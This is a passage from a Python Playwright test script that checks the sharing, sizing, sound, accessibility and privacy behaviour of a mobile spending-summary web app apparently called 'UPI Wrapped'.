    # (a little smaller since Stage 5 added the size switch and two buttons)
    check("yours: the card is big enough to read (390x844)", fb["height"] >= 400, f"{fb['width']:.0f}x{fb['height']:.0f}")
    btm = g.evaluate("document.querySelector('.card.active .share-actions [data-act=restart]').getBoundingClientRect().bottom")
    check("yours: Share, WhatsApp, Save and Start over fit without scrolling", btm <= 844, f"bottom={btm:.0f}")
    check("yours: says you can zoom, in words", "Tap to zoom" in (g.text_content(".card.active .zoom-hint") or ""))
    g.click(".card.active .share-frame")
    g.wait_for_selector(".zoom img", timeout=3000)
    g.wait_for_timeout(500)  # let the opening animation finish
    zw = g.evaluate("document.querySelector('.zoom img').getBoundingClientRect().width")
    check("yours: tapping the card shows it full size", zw >= 300, f"width={zw:.0f}")
    check("yours: still on the card with the big view open", on("yours"))
    g.click(".zoom")
    g.wait_for_timeout(200)
    check("yours: tapping again closes the big view", g.locator(".zoom").count() == 0 and on("yours"))

    # Stage 5: Story or Post size, pick your 4 boxes, Post on X, Challenge a friend.
    def preview_size():
        return g.evaluate("""() => new Promise((ok) => { const i = new Image(); i.onload = () => ok([i.naturalWidth, i.naturalHeight]);
          i.src = document.querySelector('.card.active .share-preview').src; })""")
    check("stage5: the card starts Story size (1080x1920)", preview_size() == [1080, 1920], str(preview_size()))
    src0 = g.get_attribute(".card.active .share-preview", "src")
    g.click(".card.active [data-look=post]")
    wait_js(g, f"document.querySelector('.card.active .share-preview').src !== '{src0}'", 8000)
    check("stage5: Post makes a 1080x1350 card", preview_size() == [1080, 1350], str(preview_size()))
    pb = g.locator(".card.active .share-frame").bounding_box()
    check("stage5: the frame on screen is Post-shaped", abs(pb["width"] / pb["height"] - 0.8) < 0.03, f"{pb['width']:.0f}x{pb['height']:.0f}")
    with g.expect_download() as dl:
        g.click(".card.active [data-act=save]")
    check("stage5: Save gives the Post image its own name", dl.value.suggested_filename.endswith("-post.png"), dl.value.suggested_filename)
    src1 = g.get_attribute(".card.active .share-preview", "src")
    g.click(".card.active [data-look=story]")
    wait_js(g, f"document.querySelector('.card.active .share-preview').src !== '{src1}'", 8000)
    check("stage5: back to Story size", preview_size() == [1080, 1920])

    g.click(".card.active [data-boxes]")
    sheet = g.locator(".card.active .boxes-sheet")
    sb = sheet.bounding_box()
    check("stage5: 'Change boxes' opens the picker, on screen", sheet.is_visible() and sb["y"] >= 0 and sb["y"] + sb["height"] <= 845, str(sb))
    picked = lambda: g.locator(".card.active .box-chip[aria-pressed=true]").count()
    check("stage5: 4 boxes are picked to start", picked() == 4)
    free = g.locator(".card.active .box-chip[aria-pressed=false]")
    free.first.click()
    check("stage5: can't pick a 5th", picked() == 4, g.text_content(".card.active .boxes-count"))
    g.locator(".card.active .box-chip[aria-pressed=true]").last.click()
    check("stage5: Done waits until there are 4", g.is_disabled(".card.active .boxes-done"))
    g.click(".card.active .box-chip[data-tile=chai]")
    src2 = g.get_attribute(".card.active .share-preview", "src")
    g.click(".card.active .boxes-done")
    wait_js(g, f"document.querySelector('.card.active .share-preview').src !== '{src2}'", 8000)
    check("stage5: Done closes the picker and redraws the card", not sheet.is_visible() and on("yours"))

    g.evaluate("window.__opened = []; window.open = (u) => { window.__opened.push(u); return null; }")
    with g.expect_download() as dl:
        g.click(".card.active [data-act=post-x]")
    xurl = g.evaluate("window.__opened.find((u) => String(u).startsWith('https://x.com/')) || ''")
    from urllib.parse import urlparse, parse_qs
    xtext = parse_qs(urlparse(xurl).query).get("text", [""])[0]
    check("stage5: Post on X opens X with the text ready", xurl.startswith("https://x.com/intent/post?") and "UPI Wrapped says I'm" in xtext, xtext[:60])
    check("stage5: ...and saves the Post-size image to attach", dl.value.suggested_filename.endswith("-post.png"))
    check("stage5: X text has no money", "₹" not in xtext)

    g.evaluate("window.__shared = null; navigator.share = async (d) => { window.__shared = d; }")
    g.click(".card.active [data-act=challenge]")
    wait_js(g, "!!window.__shared", 3000)
    ctext = g.evaluate("window.__shared.text")
    check("stage5: Challenge a friend sends a link with only the personality", "#vs=" in ctext and "₹" not in ctext, ctext)
    off = g.evaluate("""() => [...document.querySelectorAll('.card.active .share-icon')].map((a) => {
      const d = a.querySelector('.disc').getBoundingClientRect(); const r = document.createRange();
      r.setStart(a.lastChild, 0); r.setEnd(a.lastChild, a.lastChild.length); const t = r.getBoundingClientRect();
      return Math.abs(d.left + d.width / 2 - (t.left + t.width / 2)); })""")
    check("His report: each share icon sits centred over its word (VS over Challenge)", max(off) <= 1, str(off))
    check("stage5: the challenge sends no image", not g.evaluate("!!window.__shared.files"))
    vs = ctext.split("#vs=")[1].split()[0]
    mg.close()

    # The friend opens that link.
    fc = browser.new_context(viewport={"width": 390, "height": 844})
    fg = fc.new_page()
    fg.goto(BASE + "#vs=" + vs)
    banner = fg.text_content(".challenge-banner") or ""
    check("stage5: the friend's home screen says what you got", "Your friend got The" in banner, banner)
    bb = fg.locator("#sample").bounding_box()
    check("stage5: the banner keeps 'sample' on screen", bb["y"] + bb["height"] <= 844, f"{bb['y']:.0f}")
    fg.goto("about:blank")  # a change after # alone doesn't reload the page
    fg.goto(BASE + "#vs=nonsense")
    check("stage5: a broken link shows no banner", fg.locator(".challenge-banner").count() == 0)
    fc.close()

    # His call: sound on by default, and each interaction has its own sound.
    sc = browser.new_context(viewport={"width": 390, "height": 844})
    sg = sc.new_page()
    sg.add_init_script("window.__feel = []")
    sg.goto(BASE)
    sg.click('[data-mode="nice"]')
    sg.click('[data-mode="roast"]')
    sg.click("#sample")
    sg.wait_for_selector(".card.active")
    sg.wait_for_timeout(2500)
    check("sound: on by default", sg.get_attribute(".sound", "aria-pressed") == "true")
    check("sound: the audio engine wakes on the first tap", sg.evaluate("typeof AudioContext") == "function")
    sg.keyboard.press("ArrowRight")
    sg.wait_for_timeout(1600)
    sg.keyboard.press("ArrowLeft")
    sg.wait_for_timeout(600)
    sg.evaluate("""(cid) => { for (let k = 0; k < 40; k++) { if (document.querySelector('.card.active').dataset.id === cid) return; document.dispatchEvent(new KeyboardEvent('keydown', {key: 'ArrowRight'})); } }""", "subs")
    sg.wait_for_timeout(1200)
    qa = sg.evaluate("[...document.querySelectorAll('.card.active .quiz button')].map(b => b.textContent.trim())")
    sg.locator(".card.active .quiz button").nth(1).click()  # the sample's answer is the first: this one is wrong
    sg.wait_for_timeout(300)
    sg.evaluate("""(cid) => { for (let k = 0; k < 40; k++) { if (document.querySelector('.card.active').dataset.id === cid) return; document.dispatchEvent(new KeyboardEvent('keydown', {key: 'ArrowRight'})); } }""", "badges")
    sg.wait_for_timeout(1200)
    sg.locator(".card.active .badge.got").first.click()
    sg.locator(".card.active .badge:not(.got)").first.click()
    sg.wait_for_timeout(300)
    log = sg.evaluate("window.__feel")
    for kind, what in [("roast", "tone: roast"), ("nice", "tone: be nice"), ("pop", "a button press"), ("start", "the story opening"), ("next", "moving on"), ("back", "going back"), ("tick", "a number counting up"), ("reveal", "a number landing"), ("wrong", "a wrong answer"), ("coins", "a badge you own"), ("locked", "a locked badge")]:
        check(f"sound: {what} has its own sound", kind in log, str(sorted(set(log))))
    sc.close()

    # His call: icons line up with the letters beside them (within 1.5px).
    ALIGN = """(sel) => [...document.querySelectorAll(sel)].filter(i => i.getBoundingClientRect().width > 0).map(i => {
      const host = i.parentElement; const prev = host.style.transform; host.style.transform = 'none';
      const r = i.getBoundingClientRect();
      const t = [...host.childNodes].find(n => n.nodeType === 3 && n.textContent.trim());
      const rg = document.createRange(); rg.selectNodeContents(t); const tr = rg.getClientRects()[0];
      const cs = getComputedStyle(host); const c = document.createElement('canvas').getContext('2d');
      c.font = `${cs.fontWeight} ${cs.fontSize} ${cs.fontFamily}`;
      const m = c.measureText(t.textContent.trim()); const capH = c.measureText('H').actualBoundingBoxAscent;
      const baseline = tr.top + (tr.height + m.fontBoundingBoxAscent - m.fontBoundingBoxDescent) / 2;
      host.style.transform = prev;
      return [t.textContent.trim(), +((r.top + r.height / 2) - (baseline - capH / 2)).toFixed(1)];
    })"""
    ac = browser.new_context(viewport={"width": 390, "height": 844})
    ag = ac.new_page()
    ag.goto(BASE)
    ag.wait_for_timeout(1200)
    found = ag.evaluate(ALIGN, ".mode-btn .ico")
    ag.click("#sample")
    ag.wait_for_selector(".card.active")
    for cid, sel in [("persona", ".card.active .reel-stop .ico"), ("yours", ".card.active .zoom-hint .ico")]:
        ag.evaluate("""(cid) => { for (let k = 0; k < 40; k++) { if (document.querySelector('.card.active').dataset.id === cid) return; document.dispatchEvent(new KeyboardEvent('keydown', {key: 'ArrowRight'})); } }""", cid)
        ag.wait_for_timeout(1500)
        found += ag.evaluate(ALIGN, sel)
    check("icons: found next to text on the buttons", len(found) == 4, str(found))
    for text, off in found:
        check(f"icons: lined up with '{text}'", abs(off) <= 1.5, f"{off}px")
    ac.close()

    # 11) What the Stage 3 review found.
    fx = browser.new_context(viewport={"width": 390, "height": 844})
    g = fx.new_page()
    g.goto(BASE)
    g.click("#sample")
    g.wait_for_selector(".card.active", timeout=15000)
    g.focus(".card.active .guess-lock")
    g.keyboard.press("Space")
    g.wait_for_timeout(400)
    check("Space on a game button presses it, doesn't skip the card", on("intro") and g.locator(".card.active .score").count() == 1)
    g.keyboard.press("Tab")
    g.keyboard.press("Tab")
    g.keyboard.press("Tab")
    off = g.evaluate("!!document.activeElement.closest('.card:not(.active)')")
    check("Tab never lands on a hidden card", not off)
    g.keyboard.press("Escape")
    g.wait_for_selector("#sample", timeout=3000)
    fx.close()

    # Cards that don't fit on a short screen scroll; every game control can be
    # reached and Share/WhatsApp never sit on top of the card's words.
    for (w, h, name) in [(844, 390, "landscape"), (320, 568, "iPhone SE")]:
        sc2 = browser.new_context(viewport={"width": w, "height": h}, is_mobile=True, has_touch=True)
        g = sc2.new_page()
        g.goto(BASE)
        g.click("#sample")
        g.wait_for_selector(".card.active", timeout=15000)
        n2 = g.eval_on_selector_all(".card", "els => els.length")
        bad = []
        for i in range(n2):
            g.wait_for_timeout(900)
            r = g.evaluate("""() => { const c = document.querySelector('.card.active');
                c.scrollTop = c.scrollHeight; const cr = c.getBoundingClientRect(); const out = [];
                for (const b of c.querySelectorAll('[data-interactive] button, [data-interactive] input, button[data-interactive], .card-shares a')) {
                  b.scrollIntoView({block: 'nearest'});
                  const r = b.getBoundingClientRect(); if (!r.height) continue;
                  if (r.bottom > cr.bottom + 1 || r.top < cr.top - 1) out.push('unreachable ' + (b.className || b.tagName)); }
                const sh = c.querySelector('.card-shares');
                if (sh) { const s = sh.getBoundingClientRect();
                  for (const t of c.querySelectorAll('p, .quiz, .race, .heat-wrap, .cups')) { const q = t.getBoundingClientRect();
                    if (q.height && q.left < s.right && q.right > s.left && q.top < s.bottom && q.bottom > s.top) out.push('covered ' + t.className); } }
                return out.map(x => c.dataset.id + ': ' + x); }""")
            bad += r
            if i < n2 - 1:
                g.keyboard.press("ArrowRight")
        check(f"{name}: every game reachable, nothing covered", not bad, "; ".join(bad[:6]))
        sc2.close()

    # Reduced motion: games still work, no waiting on animations.
    rm = browser.new_context(viewport={"width": 390, "height": 844}, reduced_motion="reduce")
    r3 = rm.new_page()
    r3.goto(BASE)
    r3.click("#sample")
    r3.wait_for_selector(".card.active", timeout=15000)
    r3.evaluate("""() => { for (let k = 0; k < 30; k++) {
        if (document.querySelector('.card.active').dataset.id === 'race') return;
        document.dispatchEvent(new KeyboardEvent('keydown', {key: 'ArrowRight'})); } }""")
    r3.wait_for_timeout(300)
    r3.locator(".card.active .race .lane").first.click()
    r3.wait_for_timeout(300)
    check("reduced motion: race shows the final standings at once", r3.locator(".card.active .race.done").count() == 1)
    r3.evaluate("""() => { for (let k = 0; k < 30; k++) {
        if (document.querySelector('.card.active').dataset.id === 'chai') return;
        document.dispatchEvent(new KeyboardEvent('keydown', {key: 'ArrowRight'})); } }""")
    r3.wait_for_timeout(300)
    check("reduced motion: cups full and no dead pour button", r3.locator(".card.active .pour").count() == 0 and r3.locator(".card.active .cups svg.full").count() > 3)
    rm.close()

    # Allowed: the page-view pixel (fixed URL, no data). The leak test above is checked separately.
    outside = [u for u in requests_after_load if not u.startswith((BASE, "blob:", "data:", "https://kunalranjan.goatcounter.com/count?p=/insights-wrapped", "https://example.com/leak.gif"))]
    check("no requests left the site during use", not outside, ", ".join(outside[:5]))
    real_errors = [e for e in errors if "Content Security Policy" not in e and "ERR_TUNNEL" not in e]
    check("no page errors", not real_errors, " | ".join(real_errors[:3]))
    browser.close()

failed = [r for r in results if not r[1]]
print(f"\n{len(results) - len(failed)}/{len(results)} checks passed")
sys.exit(1 if failed else 0)
